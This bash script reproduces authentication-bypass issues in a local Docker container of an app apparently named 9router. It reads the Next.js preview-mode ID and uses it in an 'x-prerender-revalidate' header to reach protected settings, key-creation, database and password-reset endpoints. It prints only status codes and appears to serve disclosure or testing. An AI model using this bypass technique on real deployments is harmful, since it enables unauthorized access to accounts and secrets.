#!/usr/bin/env bash
# Local Docker repro for auth-bypass issues. Prints HTTP status codes only.
set -euo pipefail

CONTAINER_NAME="${CONTAINER_NAME:-9router-repro}"
BASE_URL="${BASE_URL:-}"

if [[ -z "${BASE_URL}" ]]; then
  CID=$(docker inspect -f '{{.NetworkSettings.IPAddress}}' "${CONTAINER_NAME}")
  BASE_URL="http://${CID}:20128"
fi

read_preview_id() {
  docker exec "${CONTAINER_NAME}" node -e \
    "const fs=require('fs');const p=JSON.parse(fs.readFileSync('.next/server/preview-props.json','utf8'));process.stdout.write(String(p.previewModeId));"
}

PREVIEW_ID=$(read_preview_id)

status() {
  local method=$1 path=$2
  shift 2
  curl -s -m 15 -o /dev/null -w "%{http_code}" -X "${method}" "$@" "${BASE_URL}${path}"
}

echo "GET /api/settings (no bypass header): $(status GET /api/settings)"
echo "GET /api/settings (x-prerender-revalidate): $(status GET /api/settings -H "x-prerender-revalidate: ${PREVIEW_ID}")"
echo "POST /api/keys (x-prerender-revalidate): $(status POST /api/keys -H "Content-Type: application/json" -H "x-prerender-revalidate: ${PREVIEW_ID}" -d '{"name":"sec-repro"}')"
echo "GET /api/settings/database (bypass + bogus CLI): $(status GET /api/settings/database -H "x-prerender-revalidate: ${PREVIEW_ID}" -H "x-9r-cli-token: anything")"
echo "POST /api/auth/reset-password (loopback in container): $(docker exec "${CONTAINER_NAME}" node -e "fetch('http://127.0.0.1:20128/api/auth/reset-password',{method:'POST'}).then(r=>console.log(r.status))")"